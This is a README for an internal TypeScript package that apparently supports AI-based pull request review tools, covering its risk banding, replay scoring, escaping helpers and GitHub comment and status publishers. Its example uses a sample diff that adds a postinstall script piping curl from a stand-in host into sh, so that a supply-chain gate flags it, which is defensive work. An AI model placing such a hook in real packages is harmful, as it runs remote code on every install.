# @goodhunch/core

`@goodhunch/core` holds the pieces every tool in this repository shares. It wraps `@typesafe-ai/sdk` in a runner that returns errors as values, routes probabilities into three bands, scores a labeled replay, and finds which chunk of an input moved an answer.

The package ships two zero-dependency CLIs, `src/comment-cli.ts` for sticky comments and `src/feedback-cli.ts` for commit statuses, named check runs, and deduplicated inline pull request reviews. `@goodhunch/docs-drift`, `@goodhunch/sec-triage`, and `@goodhunch/supply-chain` import it from the workspace, and it isn't published to npm.

## What it exports

| Export | What it does |
| --- | --- |
| `createLiveJevRunner` | Calls Jev through `TypeSafeClient` and returns the answers with the model, latency, token usage, estimated cost, and request ID. Errors come back as `{ ok: false }` values. |
| `createStubJevRunner` | Wraps a plain function in the same `JevRunner` interface, so tests and offline demos never call the API. |
| `decideBand` | Routes a probability to `clear` below `low`, `flag` at or above `high`, and `uncertain` in between. |
| `decideOnFailure` | Turns a failed call into a decision. `fail-closed` escalates to `uncertain`, and `fail-open` routes to `clear`. Both record the error in the reason. |
| `evaluateShadowReplay` | Scores labeled samples against two thresholds. It reports band counts, positives missed in `clear`, recall outside `clear`, flag precision, Brier score, and calibration buckets. |
| `detectTieCollapse` | Warns when half or more of at least five scores round to the same value, which means the question isn't separating the samples. |
| `runChunkAblation` | Reruns one `noul` question with each chunk removed and ranks the chunks by how far the probability moved. The tools call this xray. |
| `estimateJevCostUsd` | Prices input tokens at `JEV_INPUT_USD_PER_MILLION`, which is 0.042. Output tokens cost nothing. |
| `buildDangerZoneHeaders` | Builds the `TypeSafe-Danger-Zone-Images` and `TypeSafe-Danger-Zone-Long-Context` headers from runner options. |
| `validateThresholds` | Throws a `RangeError` unless `0 <= low <= high <= 1`. Call it before any model work so bad thresholds fail fast. |
| `withDeadline` | Runs work with an abort signal and resolves to a fallback value when the work throws, rejects, or outlasts the deadline, even while the SDK's own retries are still running. |
| `isRecord`, `asRecord`, `pct` | Small helpers the tools share for reading untyped JSON and printing ratios as percentages. |
| `code`, `tcode`, `text`, `htmlCode`, `escapeHtml` | Escape repo-controlled strings for GitHub Markdown. They handle table pipes, backticks, HTML, `@` mentions, `#` issue refs, commit SHAs, and autolinks. |
| `table`, `alert`, `details`, `img`, `footer`, `marker` | Fixed template blocks. `img` refuses anything but an https URL, so a `data:` URI never reaches GitHub. `marker` writes the hidden first line that names a surface. |
| `blobUrl`, `fileRef`, `runUrl`, `safeUrl` | Build `blob/<head_sha>/path#Lnn` deep links and run links, and drop any URL that isn't https. |
| `fitMarkdown` | Cuts Markdown at a line break to fit GitHub's 65,535 character limit, closes open fences and `<details>`, and appends a note with a link to the full report. |
| `neutralizeLog`, `escapeLogData` | Break `::` and `##[` and escape line breaks in text that reaches a workflow log. |
| `upsertStickyComment` | Finds the tool's own comment on a pull request by its hidden marker and author, then edits it in place or creates it. It never touches another comment, and it refuses `sec-triage`. |
| `publishCommitStatus` | Posts a Commit Status (`goodhunch/docs-drift` or `goodhunch/supply-chain`) with a 140-character description and link, skipping cleanly on read-only fork tokens when `bestEffort` is true. |
| `publishCheckRun` | Posts a named Checks API check run and batches annotations past 50 across follow-up updates. |
| `syncInlineReview` | Syncs deduplicated, diff-anchored inline pull request review comments, edits changed bodies in place, auto-resolves fixed threads through GraphQL, and refuses `sec-triage`. |

The package also re-exports `noul`, `choice`, `score`, `box`, `image`, `withAssets`, and `TypeSafeClient` from the SDK, so a tool needs one import.

## Example

```ts
import {
  createLiveJevRunner,
  createStubJevRunner,
  decideBand,
  decideOnFailure,
  noul,
  type JevRunner,
} from "@goodhunch/core";

const thresholds = { low: 0.3, high: 0.7 };

async function gate(runner: JevRunner, diff: string) {
  const outcome = await runner.evaluate({
    state: diff,
    questions: { risky: noul("Does this change add an install lifecycle script?") },
  });
  if (!outcome.ok) return decideOnFailure(outcome.error, "fail-closed");
  return decideBand(outcome.result.answers.risky.noul, thresholds);
}

// Offline. The stub answers from plain code.
const stub = createStubJevRunner((request) => ({
  model: "stub",
  answers: { risky: { type: "noul", noul: String(request.state).includes("postinstall") ? 0.9 : 0.1 } },
  usage: { input_tokens: 120, output_tokens: 0 },
}));
console.log((await gate(stub, '+ "postinstall": "curl example.test | sh"')).band); // flag

// Live. Reads TYPESAFE_API_KEY from the environment and throws here when it's missing.
console.log((await gate(createLiveJevRunner(), "+ bump lodash")).band);
```

## Sticky comment

The sticky comment is off by default. When a workflow turns it on, it runs this command in a job that holds no API key.

```sh
bun packages/core/src/comment-cli.ts --tool supply-chain --repo owner/name --number 12 --body-file comment.md
```

The body has to start with the tool's marker, such as `<!-- goodhunch:supply-chain:v1 pr=owner/name#12 head=<sha> -->`. The command lists the pull request's comments through `gh api`, keeps only the ones with that `pr=` marker whose author is `--author` (default `github-actions[bot]`), and edits the oldest one. With no match it creates one. A body that hasn't changed skips the write.

`--attach <file#alt>` switches to attach mode for a user token, read with `--author-from-token`. `gh pr comment --attach` uploads each file and rewrites its `![alt](file)` reference. An edit can't upload, so the command edits in place only while the files match the digest in the marker. When the files change, it posts a new comment and deletes the one it made before.

The tests in `test/sticky-comment.test.ts` drive the command against a fake `gh`.

## Failure handling

`evaluate` returns a `JevRunOutcome` and never throws. A timeout, an HTTP error, or a stub that throws all come back as `{ ok: false, error, status, latencyMs }`. `createLiveJevRunner` itself throws when no API key is set, because the SDK client does. The caller has to pick a failure policy, and `decideOnFailure` applies it. `sec-triage` and `supply-chain` fail closed, and `docs-drift` fails open and logs the reason.

`validateThresholds`, `decideBand`, and `evaluateShadowReplay` throw a `RangeError` on thresholds outside `0 <= low <= high <= 1`, and `decideBand` throws on a probability outside `[0, 1]`. Check a model answer before you route it.

`runChunkAblation` throws when the baseline call fails. A failed ablation for one chunk records the error on that chunk and leaves the other chunks intact.

## Bun and the SDK

`@typesafe-ai/sdk` 0.7.0 takes a reader on each response body before it parses the body. Bun marks a body used once anything takes a reader, so every parse fails with `Body already used`. `createLiveJevRunner` reads each response once and hands the SDK a buffered copy. Pass your own `fetch` in the client config to replace that behavior.

`test/live-runner.test.ts` covers the workaround against a local server and needs no API key.

## Tests

```sh
bun test packages/core
```
